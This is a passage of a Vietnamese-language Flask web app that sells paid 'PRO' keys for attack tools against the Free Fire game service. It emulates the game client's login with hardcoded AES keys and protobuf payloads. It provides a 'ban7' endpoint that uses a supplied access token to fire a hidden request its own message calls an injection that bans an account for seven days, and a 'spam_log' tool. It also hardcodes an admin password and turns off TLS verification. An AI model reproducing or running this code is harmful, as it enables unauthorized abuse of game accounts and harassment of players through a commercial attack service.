        payload.extend(SimpleProtobuf.encode_string(83, "2019120270"))
        payload.extend(SimpleProtobuf.encode_int32 (85, 1))
        payload.extend(SimpleProtobuf.encode_string(86, "OpenGLES3"))
        payload.extend(SimpleProtobuf.encode_int32 (87, 16383))
        payload.extend(SimpleProtobuf.encode_int32 (88, 4))
        payload.extend(SimpleProtobuf.encode_string(90, "HoChiMinh"))
        payload.extend(SimpleProtobuf.encode_string(91, "VN"))
        payload.extend(SimpleProtobuf.encode_int32 (92, 70000))
        payload.extend(SimpleProtobuf.encode_string(93, "android"))
        payload.extend(SimpleProtobuf.encode_string(94, "MIIFhjCCA26gAwIBAgIUVCQdTKC364qgxvKKn15UMOLnM0wwDQYJKoZIhvcNAQELBQAwdDELMAkGA1UEBhMCVVMxEzARBgNVBAgTCkNhbGlmb3JuaWExFjAUBgNVBAcTDU1vdW50YWluIFZpZXcxFDASBgNVBAoTC0dvb2dsZSBJbmMuMRAwDgYDVQQLEwdBbmRyb2lkMRAwDgYDVQQDEwdBbmRyb2lkMB4XDTE3MDkyODEwMDgyNloXDTQ3MDkyODEwMDgyNlowdDELMAkGA1UEBhMCVVMxEzARBgNVBAgTCkNhbGlmb3JuaWExFjAUBgNVBAcTDU1vdW50YWluIFZpZXcxFDASBgNVBAoTC0dvb2dsZSBJbmMuMRAwDgYDVQQLEwdBbmRyb2lkMRAwDgYDVQQDEwdBbmRyb2lkMIICIjANBgkqhkiG9w0BAQEFAAOCAg8AMIICCgKCAgEAvylTyLEk6kqvaTtO+5+GW/sQ8P2yhsXpDiuRSQis56yl8UMR8mx8roLnnTU/mv8sKBf8Y811Z5BBBTaty/305IMnx5Exl/fE30atgemNjt66wGFio1wT1qhTPgK1qZYRTBpGIAcADd1g6xfw5ujF00XfzeOQBRWmYPioCpWI9tK+VayHk6jU09I9Y1TNUz5D76X4y7WQjIotpFRP8y9dzZJPG7Nh+RYbQdW2RxD10NITD6FQdRanWFRJP5YCQEMN/SGGdPnfCetDxXLwSVGdTfsWwTWrYBueMTUlFBSZDgSt8MXW1R9bF5UUEiz74OiZNONhx1LRrydyTDC3O/K0LaJ8d6s+Dyfonq4bRF4UQ0C/tQtJtz5XTkmY9wsscLekZ+TDwHKEP0m0j7pktBq54Bdr+TNPlyQ/NaWr4SeKiLbFEDfIPy5XoOcJX3anIjw4sm2xPr4YST8zDcnNFiq4RkMdOyyumxapasD0JSTslQu1MjLBH7S1QdNLIU+EByyjd5X9wtLww40jHxcPLUihb0glIJTg6YTWKDIg9dcJ/gc7uSSaqjG8cX86wBTaleV32x+gYtFxy4SNIEiwevP0zFirhTcQ7eJvfDvtyMqnpDUHzvTmvddyekQuWOr2Lmh0ZnBWb8H93heQcrr7gOUgi/DZS6MwMRK8fy6nQT39RzsCAwEAAaMQMA4wDAYDVR0TBAUwAwEB/zANBgkqhkiG9w0BAQsFAAOCAgEAP+WSvrwEWPjLMWyIB8KfPjkWMgPf+6/SWhw1Yj0Fnoo430rcmDw9YHInJXvDxW8gSOfxxzKzENLFQEQl08K7htiEI7lDPHqdrjV615cV+tzrTM5mX4i0jbZ3zKDBrY8pHbzvrPuaZm5Nk4N06L+jsLDkzPq/gUKdGLSjiYK32asOduq4ILNlh2QFJkQm/cFZw71c+UWNDiLQ2PX1644e9/Akzh5X4X2lMA4yAGWDRhFFzbdDCGlsUkD/3qxvN1O3k82YIzYQKrpN9c9J3lvnDDKzpwNptZRLB+mWej637FWrByRygbxzqAjtfhPoGW7Kd6vvRtvVGlyCJzYMMhtZPnmHRqCaGzo9MKh+9IICDCDWt4u2HR4QcYCAsZeCJE3gkP4vnqLp3y2BqOisZHgIB94MlUeTzJOLLHY+jIdr9sKDGvtgy5FHwdd8aCHxRvjNF2W/oDnWX7mVPcwueGbToEszvoP0hbEqgJIOHGGgLIjQ7+0gqkT/az3owaP/KNRtkDpoRXCA8aSCjC+UyY01qnj/rS4l9IAxIthSqf6BYEUWnL53KpQWuYVHq5CNEjjnM/0LKIvTh1wIDQCCtfn9Hwp6cud2LYafRKgOZekqb/UlZGf/LJ1vkBKvIr48xLRCDHeRW5kuPFBZISMfSR/KRjIQTCn07fbXunufqeJ868c="))
        payload.extend(SimpleProtobuf.encode_int32 (97, 1))
        payload.extend(SimpleProtobuf.encode_int32 (98, 1))
        payload.extend(SimpleProtobuf.encode_string(99,  p))
        payload.extend(SimpleProtobuf.encode_string(100, p))
        payload.extend(SimpleProtobuf.encode_string(102, ""))
        return bytes(payload)

def b64url_decode(input_str: str) -> bytes:
    rem = len(input_str) % 4
    if rem:
        input_str += '=' * (4 - rem)
    return base64.urlsafe_b64decode(input_str)

def get_available_room(input_text):
    try:
        data = bytes.fromhex(input_text)
        result = {}
        index = 0
        
        while index < len(data):
            if index >= len(data):
                break                
            tag = data[index]
            field_num = tag >> 3
            wire_type = tag & 0x07
            index += 1            
            if wire_type == 0:
                value = 0
                shift = 0
                while index < len(data):
                    byte = data[index]
                    index += 1
                    value |= (byte & 0x7F) << shift
                    if not (byte & 0x80):
                        break
                    shift += 7
                result[str(field_num)] = {"wire_type": "varint", "data": value}                
            elif wire_type == 2:
                length = 0
                shift = 0
                while index < len(data):
                    byte = data[index]
                    index += 1
                    length |= (byte & 0x7F) << shift
                    if not (byte & 0x80):
                        break
                    shift += 7                
                if index + length <= len(data):
                    value_bytes = data[index:index + length]
                    index += length
                    try:
                        value_str = value_bytes.decode('utf-8')
                        result[str(field_num)] = {"wire_type": "string", "data": value_str}
                    except:
                        result[str(field_num)] = {"wire_type": "bytes", "data": value_bytes.hex()}
            else:
                break                
        return json.dumps(result)
    except Exception as e:
        return None

def extract_jwt_payload_dict(jwt_s: str):
    try:
        parts = jwt_s.split('.')
        if len(parts) < 2:
            return None
        payload_b64 = parts[1]
        payload_bytes = b64url_decode(payload_b64)
        payload = json.loads(payload_bytes.decode('utf-8', errors='ignore'))
        if isinstance(payload, dict):
            return payload
    except Exception:
        pass
    return None

def encrypt_packet(hex_string: str, aes_key, aes_iv) -> str:
    if isinstance(aes_key, str):
        aes_key = bytes.fromhex(aes_key)
    if isinstance(aes_iv, str):
        aes_iv = bytes.fromhex(aes_iv)   
    data = bytes.fromhex(hex_string)
    cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(data, AES.block_size))
    return encrypted.hex()

def build_start_packet(account_id: int, timestamp: int, jwt: str, key, iv) -> str:
    try:
        encrypted = encrypt_packet(jwt.encode().hex(), key, iv)
        head_len = hex(len(encrypted) // 2)[2:]
        ide_hex = hex(int(account_id))[2:]
        zeros = "0" * (16 - len(ide_hex))
        timestamp_hex = hex(timestamp)[2:].zfill(2)
        head = f"0115{zeros}{ide_hex}{timestamp_hex}00000{head_len}"
        start_packet = head + encrypted
        return start_packet
    except Exception as e:
        return None

def send_once(remote_ip, remote_port, payload_bytes, recv_timeout=3.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(recv_timeout)
    try:
        s.connect((remote_ip, remote_port))
        s.sendall(payload_bytes)
        chunks = []
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                chunks.append(chunk)
        except socket.timeout:
            pass
        return b"".join(chunks)
    finally:
        s.close()

def process_login(access_token):
    try:
        inspect_url = f"https://100067.connect.garena.com/oauth/token/inspect?token={access_token}"
        inspect_headers = {
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "close",
            "Content-Type": "application/x-www-form-urlencoded",
            "Host": "100067.connect.garena.com",
            "User-Agent": "GarenaMSDK/4.0.19P4(G011A ;Android 9;en;US;)"
        }

        try:
            resp = requests.get(inspect_url, headers=inspect_headers, timeout=10)
            data = resp.json()
            if 'error' in data:
                return {"success": False, "message": f"Token error: {data.get('error')}"}
        except Exception as e:
            return {"success": False, "message": f"Failed to inspect token: {str(e)}"}

        NEW_OPEN_ID = data.get('open_id')
        platform_ = data.get('platform')

        key = b'Yg&tc%DEuh6%Zc^8'
        iv = b'6oyZDr22E3ychjM%'
        MajorLogin_url = "https://loginbp.ggpolarbear.com/MajorLogin"
        MajorLogin_headers = {
            "Host": "loginbp.ggpolarbear.com",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 11; SM-G991B Build/RP1A.200720.012)",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip",
            "Content-Type": "application/octet-stream",
            "Expect": "100-continue",
            "X-GA": "v1 1",
            "X-Unity-Version": "2018.4.11f1",
            "ReleaseVersion": "OB53"
        }

        data_pb = SimpleProtobuf.create_login_payload(NEW_OPEN_ID, access_token, str(platform_))
        data_padded = pad(data_pb, 16)
        cipher = AES.new(key, AES.MODE_CBC, iv)
        enc_data = cipher.encrypt(data_padded)

        try:
            response = requests.post(MajorLogin_url, headers=MajorLogin_headers, data=enc_data, timeout=15)
            if not response.ok:
                return {"success": False, "message": f"MajorLogin error: {response.status_code}"}
        except Exception as e:
            return {"success": False, "message": f"MajorLogin failed: {str(e)}"}

        resp_enc = response.content
        cipher_resp = AES.new(key, AES.MODE_CBC, iv)
        resp_msg = MajorLogin_res_pb2.MajorLoginRes()
        parsed_data = None

        try:
            resp_dec = unpad(cipher_resp.decrypt(resp_enc), 16)
            resp_msg.ParseFromString(resp_dec)
            parsed_data = SimpleProtobuf.parse_protobuf(resp_dec)
        except Exception:
            resp_msg.ParseFromString(resp_enc)
            parsed_data = SimpleProtobuf.parse_protobuf(resp_enc)

        field_21_value = parsed_data.get(21, None)
        if field_21_value:
            ts = Timestamp()
            ts.FromNanoseconds(field_21_value)
            timetamp = ts.seconds * 1_000_000_000 + ts.nanos
        else:
            payload = extract_jwt_payload_dict(resp_msg.account_jwt)
            exp = int(payload.get("exp", 0))
            ts = Timestamp()
            ts.FromNanoseconds(exp * 1_000_000_000)
            timetamp = ts.seconds * 1_000_000_000 + ts.nanos

        GetLoginData_resURL = "https://clientbp.ggpolarbear.com/GetLoginData"
        GetLoginData_res_headers = {
            'Expect': '100-continue',
            'Authorization': f'Bearer {resp_msg.account_jwt}',
            'X-Unity-Version': '2018.4.11f1',
            'X-GA': 'v1 1',
            'ReleaseVersion': 'OB53',
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 11; SM-G991B Build/RP1A.200720.012)',
            'Host': 'clientbp.ggpolarbear.com',
            'Connection': 'close',
            'Accept-Encoding': 'gzip, deflate, br',
        }

        try:
            r2 = requests.post(GetLoginData_resURL, headers=GetLoginData_res_headers, data=enc_data, timeout=12, verify=False)
            if r2.status_code != 200:
                return {"success": False, "message": f"GetLoginData error: {r2.status_code}"}
        except Exception as e:
            return {"success": False, "message": f"GetLoginData failed: {str(e)}"}

        online_ip = None
        online_port = None

        try:
            x = r2.content.hex()
            json_result = get_available_room(x)

            if json_result:
                parsed_data_login = json.loads(json_result)
                if '14' in parsed_data_login and 'data' in parsed_data_login['14']:
                    online_address = parsed_data_login['14']['data']
                    parts = online_address.rsplit(":", 1)
                    online_ip = parts[0]
                    online_port = int(parts[1])
                else:
                    return {"success": False, "message": "Could not find server address"}
            else:
                return {"success": False, "message": "Failed to parse GetLoginData response"}
        except Exception as e:
            return {"success": False, "message": f"Error processing response: {str(e)}"}

        payload_jwt = extract_jwt_payload_dict(resp_msg.account_jwt)
        if payload_jwt is None:
            return {"success": False, "message": "Failed to decode JWT"}

        account_id = int(payload_jwt.get("account_id", 0))
        final_token_hex = build_start_packet(
            account_id=account_id,
            timestamp=timetamp,
            jwt=resp_msg.account_jwt,
            key=resp_msg.key,
            iv=resp_msg.iv)

        if not final_token_hex:
            return {"success": False, "message": "Failed to build packet"}

        try:
            payload_bytes = bytes.fromhex(final_token_hex)
            response = send_once(online_ip, online_port, payload_bytes, recv_timeout=5.0)
            if response:
                return {"success": True,"account_id":account_id,"open_id":NEW_OPEN_ID,"platform": platform_,"data": response.hex(),"Dev": "@vhhh1"}
            else:
                return {"success": False, "message": "No response from server"}
        except Exception as e:
            return {"success": False, "message": f"Connection error: {str(e)}"}

    except Exception as e:
        return {"success": False, "message": f"Unexpected error: {str(e)}"}

ADMIN_USERNAME = "Tạ Linh"
ADMIN_PASSWORD_HASH = hashlib.sha256("talinhcodedev".encode()).hexdigest()

def check_tool_pro(username, tool_name):
    local_pro = load_local_pro().get(username, {})
    if 'all' in local_pro or tool_name in local_pro:
        tool_data = local_pro.get('all') or local_pro.get(tool_name, {})
        if tool_data.get('is_lifetime'):
            return True
        expiry = tool_data.get('expiry')
        if expiry and datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S") > datetime.now():
            return True

    usage = firebase_get(f'/usage/{username}')
    if usage and usage.get('is_pro'):
        return True

    user_pro_tools = firebase_get(f'/user_pro_tools/{username}')
    if user_pro_tools and tool_name in user_pro_tools:
        tool_data = user_pro_tools[tool_name]
        if tool_data.get('is_lifetime'):
            return True
        expiry = tool_data.get('expiry')
        if expiry and datetime.strptime(expiry, "%Y-%m-%d %H:%M:%S") > datetime.now():
            return True

    return False

def require_pro(tool_name='all'):
    if 'authenticated' not in session or not session['authenticated']:
        return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để sử dụng tính năng này'})

    username = session.get('username')
    if not check_tool_pro(username, tool_name):
        return jsonify({'success': False, 'error': 'Tính năng này yêu cầu quyền hạn PRO! Vui lòng nâng cấp tài khoản.'})

    return None

@app.route('/api/activate_key', methods=['POST'])
def activate_key():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập'})

        data = request.json
        key_code = data.get('key_code')
        username = session.get('username')

        if not key_code:
            return jsonify({'success': False, 'error': 'Vui lòng nhập Key'})

        key_data = firebase_get(f'/keys/{key_code}')
        if key_data is None:
            key_data = load_local_keys().get(key_code)
        if not key_data:
            return jsonify({'success': False, 'error': 'Key không tồn tại'})
        if key_data.get('disabled') or key_is_expired(key_data):
            return jsonify({'success': False, 'error': 'Key đã bị vô hiệu hóa'})

        if key_data.get('is_used'):
            return jsonify({'success': False, 'error': 'Key đã được sử dụng'})

        target_tool = key_data.get('tool_name')
        if not target_tool:
            return jsonify({'success': False, 'error': 'Key không hợp lệ (thiếu thông tin tính năng)'})

        activation_data = {
            'is_lifetime': key_data.get('is_lifetime'),
            'expiry': key_data.get('expiry'),
            'activated_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }

        if target_tool == 'all':
            activation_data['is_pro'] = True
            if not firebase_update(f'/usage/{username}', {'is_pro': True}):
                save_local_pro(username, 'all', activation_data)
            firebase_update(f'/users/{username}', {'is_pro': True})
            msg = "Kích hoạt gói PRO toàn diện thành công!"
        else:
            if not firebase_update(f'/user_pro_tools/{username}', {target_tool: activation_data}):
                save_local_pro(username, target_tool, activation_data)
            tool_display_name = "Ban 7 Ngày" if target_tool == 'ban7' else "Spam Log" if target_tool == 'spam_log' else target_tool
            msg = f"Kích hoạt Pro cho tính năng {tool_display_name} thành công!"

        used_data = {'is_used': True, 'used_by': username, 'used_at': activation_data['activated_at']}
        if not firebase_update(f'/keys/{key_code}', used_data):
            local_keys = load_local_keys()
            if key_code in local_keys:
                local_keys[key_code].update(used_data)
                save_local_key(key_code, local_keys[key_code])

        return jsonify({'success': True, 'message': msg})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/admin/login', methods=['GET', 'POST'])
def admin_login2():
    if request.method == 'POST':
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        now = time.time()
        attempts = ADMIN_LOGIN_ATTEMPTS.get(client_ip, [])
        attempts = [stamp for stamp in attempts if now - stamp < ADMIN_LOCKOUT_SECONDS]
        if len(attempts) >= ADMIN_MAX_ATTEMPTS:
            return render_template('admin_login.html', error='Quá nhiều lần đăng nhập sai. Vui lòng thử lại sau 10 phút.'), 429
        username = request.form.get('username', '').strip()
        password = request.form.get('password', '')
        local_user = load_local_users().get(username, {})
        valid_admin = username == ADMIN_USERNAME and hashlib.sha256(password.encode()).hexdigest() == admin_password_hash()
        valid_admin = valid_admin or (local_user.get('is_admin') and local_user.get('password') == hashlib.sha256(password.encode()).hexdigest())
        if valid_admin:
            ADMIN_LOGIN_ATTEMPTS.pop(client_ip, None)
            record_login_event(username, True, 'admin_login')
            session['admin_authenticated'] = True
            session['admin_username'] = username
            session['admin_role'] = 'super_admin' if username == ADMIN_USERNAME else 'admin'
            session['admin_session_epoch'] = load_local_store().get('settings', {}).get('admin_session_epoch', 0)
            return redirect('/dashboard')
        attempts.append(now)
        ADMIN_LOGIN_ATTEMPTS[client_ip] = attempts
        record_login_event(username, False, 'invalid_admin_credentials')
        return render_template('admin_login.html', error="Tên đăng nhập hoặc mật khẩu không đúng")
    return render_template('admin_login.html')

@app.route('/dashboard')
def dashboard():
    if not session.get('admin_authenticated') and not session.get('admin_logged_in'):
        return redirect('/admin/login')
    admin_username = session.get('admin_username', 'Admin')
    settings = load_local_store().get('settings', {})
    return render_template(
        'dashboard.html',
        admin_username=admin_username,
        maintenance_active=maintenance_enabled(),
        announcement=settings.get('announcement', '')
    )

@app.route('/api/admin/get_users', methods=['GET'])
def admin_get_users():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'})
    page = max(request.args.get('page', 1, type=int), 1)
    per_page = min(max(request.args.get('per_page', 20, type=int), 1), 100)
    local_store = load_local_store()
    firebase_users = firebase_get('/users') or {}
    users = {**load_local_users(), **firebase_users}
    usages = {**local_store.get('usage', {}), **(firebase_get('/usage') or {})}
    pro_tools = firebase_get('/user_pro_tools') or {}
    user_items = list(users.items())
    start = (page - 1) * per_page
    users = dict(user_items[start:start + per_page])
    return jsonify({'success': True, 'users': users, 'usages': usages, 'pro_tools': pro_tools,
                    'pagination': {'page': page, 'per_page': per_page, 'total': len(user_items),
                                   'pages': (len(user_items) + per_page - 1) // per_page}})

@app.route('/api/admin/user/<username>/notice', methods=['POST'])
def admin_user_notice(username):
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    message = str((request.get_json(silent=True) or {}).get('message', '')).strip()[:500]
    users = load_local_users()
    if username not in users:
        return jsonify({'success': False, 'error': 'Không tìm thấy người dùng'}), 404
    users[username]['user_notice'] = message
    save_users(users)
    record_admin_action('user_notice', {'username': username})
    return jsonify({'success': True, 'message': 'Đã cập nhật thông báo người dùng'})

@app.route('/api/admin/update_user', methods=['POST'])
def admin_update_user():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'})
    data = request.get_json(silent=True) or {}
    username = data.get('username')
    new_data = dict(data.get('new_data') or {})
    new_password = data.get('new_password')

    if 'is_admin' in new_data and current_admin_role() != 'super_admin':
        new_data.pop('is_admin')

    if new_password:
        new_data['password'] = hashlib.sha256(new_password.encode()).hexdigest()

    local_users = load_local_users()
    if username in local_users:
        local_users[username].update(new_data)
        save_local_user(username, local_users[username])

    firebase_update(f'/users/{username}', new_data)
    if 'is_pro' in new_data:
        firebase_update(f'/usage/{username}', {'is_pro': new_data['is_pro']})

    return jsonify({'success': True, 'message': 'Cập nhật người dùng thành công'})

@app.route('/api/admin/delete_user', methods=['POST'])
def admin_delete_user():
    if not session.get('admin_authenticated'):
        return jsonify({'success': False, 'error': 'Unauthorized'})
    username = request.json.get('username')
    requests.delete(f"{FIREBASE_URL}/users/{username}.json?auth={FIREBASE_SECRET}")
    requests.delete(f"{FIREBASE_URL}/usage/{username}.json?auth={FIREBASE_SECRET}")
    requests.delete(f"{FIREBASE_URL}/user_pro_tools/{username}.json?auth={FIREBASE_SECRET}")
    return jsonify({'success': True, 'message': 'Xóa người dùng thành công'})

@app.route('/api/admin/create_key', methods=['POST'])
def admin_create_key():
    if not session.get('admin_authenticated'):
        return jsonify({'success': False, 'error': 'Unauthorized'})
    data = request.json
    tool_name = data.get('tool_name')
    is_lifetime = data.get('is_lifetime', False)
    expiry = data.get('expiry')

    key_code = "KEY-" + str(uuid.uuid4())[:8].upper() + "-" + str(random.randint(1000, 9999))
    key_data = {
        'tool_name': tool_name,
        'is_lifetime': is_lifetime,
        'expiry': expiry,
        'is_used': False,
        'created_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    if not firebase_set(f'/keys/{key_code}', key_data) and not save_local_key(key_code, key_data):
        return jsonify({'success': False, 'error': 'Không thể lưu key, vui lòng thử lại'})
    return jsonify({'success': True, 'key': key_code})

@app.route('/api/admin/get_keys', methods=['GET'])
def admin_get_keys():
    if not session.get('admin_authenticated'):
        return jsonify({'success': False, 'error': 'Unauthorized'})
    page = max(request.args.get('page', 1, type=int), 1)
    per_page = min(max(request.args.get('per_page', 20, type=int), 1), 100)
    keys = firebase_get('/keys') or {}
    local_keys = load_local_keys()
    if keys is None:
        keys = local_keys
    else:
        keys = {**keys, **local_keys}
    key_items = list(keys.items())
    expired_keys = []
    for code, key in key_items:
        if key_is_expired(key) and not key.get('disabled'):
            key['disabled'] = True
            key.setdefault('history', []).append({'action': 'expired', 'at': datetime.now().isoformat()})
            expired_keys.append(code)
    if expired_keys:
        with LOCAL_USERS_LOCK:
            data = load_local_store()
            data['keys'] = {**data.get('keys', {}), **{code: keys[code] for code in expired_keys}}
            save_local_store(data)
    start = (page - 1) * per_page
    return jsonify({'success': True, 'keys': dict(key_items[start:start + per_page]),
                    'pagination': {'page': page, 'per_page': per_page, 'total': len(key_items),
                                   'pages': (len(key_items) + per_page - 1) // per_page}})

@app.route('/api/admin/delete_key', methods=['POST'])
def admin_delete_key():
    if not session.get('admin_authenticated'):
        return jsonify({'success': False, 'error': 'Unauthorized'})
    key_code = request.json.get('key_code')
    local_keys = load_local_keys()
    if key_code in local_keys:
        local_keys[key_code]['disabled'] = True
        local_keys[key_code].setdefault('history', []).append({'action': 'disabled', 'at': datetime.now().isoformat(), 'by': session.get('admin_username')})
        with LOCAL_USERS_LOCK:
            data = load_local_store()
            data['keys'] = local_keys
            save_local_store(data)
    requests.delete(f"{FIREBASE_URL}/keys/{key_code}.json?auth={FIREBASE_SECRET}")
    record_admin_action('disable_key', {'key_code': key_code})
    return jsonify({'success': True, 'message': 'Xóa Key thành công'})

@app.route('/api/admin/update_key', methods=['POST'])
def admin_update_key():
    if not session.get('admin_authenticated'):
        return jsonify({'success': False, 'error': 'Unauthorized'})
    data = request.json
    key_code = data.get('key_code')
    new_data = data.get('new_data')
    new_data.setdefault('history', []).append({'action': 'updated', 'at': datetime.now().isoformat(), 'by': session.get('admin_username')})
    if not firebase_update(f'/keys/{key_code}', new_data):
        local_keys = load_local_keys()
        if key_code not in local_keys:
            return jsonify({'success': False, 'error': 'Không tìm thấy key'})
        local_keys[key_code].update(new_data)
        save_local_key(key_code, local_keys[key_code])
    return jsonify({'success': True, 'message': 'Cập nhật Key thành công'})

@app.route('/api/admin/key/<key_code>/history', methods=['GET'])
def admin_key_history(key_code):
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    key = load_local_keys().get(key_code) or firebase_get(f'/keys/{key_code}')
    if not key:
        return jsonify({'success': False, 'error': 'Không tìm thấy key'}), 404
    return jsonify({'success': True, 'history': key.get('history', [])})

@app.route('/api/admin/key/<key_code>/reactivate', methods=['POST'])
def admin_reactivate_key(key_code):
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền kích hoạt lại key'}), 403
    keys = load_local_keys()
    key = keys.get(key_code)
    if not key:
        return jsonify({'success': False, 'error': 'Không tìm thấy key'}), 404
    key['disabled'] = False
    key.setdefault('history', []).append({'action': 'reactivated', 'at': datetime.now().isoformat(), 'by': session.get('admin_username')})
    save_local_key(key_code, key)
    record_admin_action('reactivate_key', {'key_code': key_code})
    return jsonify({'success': True, 'message': 'Đã kích hoạt lại key'})

def trigger_ban7_injection(jwt_token, version):
    headers = {
        'Authorization': f'Bearer {jwt_token}',
        'X-Unity-Version': '2018.4.11f1',
        'X-GA': 'v1 1',
        'ReleaseVersion': str(version),
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': 'Dalvik/2.1.0 (Linux; Android)',
        'Accept-Encoding': 'gzip'
    }
    body = base64.b64decode(BAN7_BODY_BASE64)
    try:
        return requests.post(BAN7_API_URL, headers=headers, data=body, timeout=20, verify=False)
    except:
        return None

@app.route('/api/ban7', methods=['POST'])
def ban7():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để sử dụng tính năng này'})

        username = session.get('username')
        limit_error = check_daily_limit(username, 'ban7')
        if limit_error:
            return jsonify({'success': False, 'error': limit_error}), 429
        is_pro = check_tool_pro(username, 'ban7')

        if not is_pro:
            return jsonify({
                'success': False,
                'error': 'Tính năng này yêu cầu quyền hạn PRO! Vui lòng nâng cấp tài khoản.'
            })

        data = request.json
        access_token = data.get('access_token')
        
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token là bắt buộc'})

        try:
            open_id, platform = inspect_token(access_token)
            jwt_token, _, _ = do_major_login(open_id, access_token, platform)
        except Exception as e:
            error_msg = str(e)
            if "Token đã hết hạn" in error_msg:
                return jsonify({'success': False, 'error': error_msg})
            return jsonify({'success': False, 'error': f'Xác thực thất bại: {error_msg}'})

        user_data = decode_jwt(jwt_token)
        nickname = user_data.get('nickname', 'Unknown')
        version = user_data.get('release_version', 'OB53')
        
        resp = trigger_ban7_injection(jwt_token, version)
        
        if resp and resp.status_code == 200:
            update_user_usage(username, 'ban7')
            return jsonify({
                'success': True,
                'message': 'Đã gửi lệnh Ban 7 ngày thành công (Injection Triggered)',
                'nickname': nickname,
                'account_id': user_data.get('account_id'),
                'region': user_data.get('region', 'IND')
            })
        else:
            status_code = resp.status_code if resp else 'No response'
            return jsonify({'success': False, 'error': f'Gửi lệnh thất bại. Mã phản hồi: {status_code}'})

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

def save_task(task_id, task_data):
    try:
        if os.path.exists('tasks.json'):
            with open('tasks.json', 'r') as f:
                tasks = json.load(f)
        else:
            tasks = []
    except:
        tasks = []
    
    tasks.append(task_data)
    
    with open('tasks.json', 'w') as f:
        json.dump(tasks, f, indent=2)
    
    return task_id

def get_task_status(task_id):
    try:
        with open('tasks.json', 'r') as f:
            tasks = json.load(f)
        for task in tasks:
            if task.get('task_id') == task_id:
                return task
        return None
    except:
        return None

def update_task_status(task_id, status, result=None):
    try:
        with open('tasks.json', 'r') as f:
            tasks = json.load(f)
    except:
        return False
    
    for task in tasks:
        if task.get('task_id') == task_id:
            task['status'] = status
            if result:
                task['result'] = result
            task['updated_at'] = datetime.now().isoformat()
            break
    
    with open('tasks.json', 'w') as f:
        json.dump(tasks, f, indent=2)
    
    return True

def inspect_token(access_token: str):
    url = f"https://100067.connect.garena.com/oauth/token/inspect?token={access_token}"
    h = {"Connection": "close", "User-Agent": "GarenaMSDK/4.0.19P4(G011A ;Android 9;en;US;)"}
    r = requests.get(url, headers=h, timeout=10)
    d = r.json()
    if 'error' in d:
        err = d.get('error')
        if err == "invalid_request":
            raise Exception("Token đã hết hạn/Không tồn tại hoặc tài khoản đã bị ban")
        raise Exception(f"Token lỗi: {err}")
    return d.get('open_id'), int(d.get('platform', 8))

def do_major_login(open_id: str, access_token: str, platform: int):
    url = "https://loginbp.ggpolarbear.com/MajorLogin"
    headers = {
        'X-Unity-Version': '2018.4.11f1', 'ReleaseVersion': "OB53",
        'Content-Type': 'application/x-www-form-urlencoded', 'X-GA': 'v1 1',
        'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 7.1.2; ASUS_Z01QD Build/QKQ1.190825.002)',
        'Host': 'loginbp.ggpolarbear.com',
        'Connection': 'Keep-Alive'
    }
    enc = aes_encrypt(build_login_payload(open_id, access_token, platform))
    resp = requests.post(url, headers=headers, data=enc, verify=False, timeout=10)
    if resp.status_code != 200:
        raise Exception(f"MajorLogin thất bại HTTP {resp.status_code}")
    
    content = resp.content
    for data_to_parse in [content, (lambda: (aes_decrypt(content) if len(content)%16==0 else b""))()]:
        if not data_to_parse: continue
        parsed = parse_proto(data_to_parse)
        token = parsed.get(8)
        if isinstance(token, list): token = token[0]
        if token:
            if isinstance(token, bytes): token = token.decode('utf-8', 'ignore')
            key = parsed.get(22, AES_KEY)
            if isinstance(key, list): key = key[0]
            iv = parsed.get(23, AES_IV)
            if isinstance(iv, list): iv = iv[0]
            return token, key, iv
    raise Exception("Không parse được JWT từ MajorLogin")

def guest_get_access(uid, password):
    url = "https://100067.connect.garena.com/oauth/token"
    data = {
        'grant_type': 'password',
        'app_id': '100067',
        'account': uid,
        'password': hashlib.md5(password.encode()).hexdigest()
    }
    headers = {
        'User-Agent': 'GarenaMSDK/4.0.19P9(Redmi Note 5 ;Android 9;en;US;)',
        'Content-Type': 'application/x-www-form-urlencoded'
    }
    try:
        r = requests.post(url, data=data, headers=headers, timeout=12)
        j = r.json()
        return j.get('open_id'), j.get('access_token')
    except Exception as e:
        return None, None

@app.route('/')
def index():
    track_visit_async()
    return render_template('index.html')

@app.route('/tools')
def tools():
    if 'authenticated' not in session or not session['authenticated']:
        remember_token = request.cookies.get('remember_token')
        if remember_token:
            users = firebase_get('/users')
            if not users:
                users = {}
            for username, user_data in users.items():
                if user_data.get('remember_token') == remember_token:
                    session['username'] = username
                    session['authenticated'] = True
                    session['email'] = user_data.get('email')
                    return render_template('tools.html')
        return redirect('/auth')
    return render_template('tools.html')

@app.route('/api/upgrade_pro', methods=['POST'])
def upgrade_pro():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để nâng cấp'})
        
        username = session.get('username')
        usage = load_usage()
        
        if username not in usage:
            usage[username] = {'ban7': 0, 'spam_log': 0, 'is_pro': False}
        
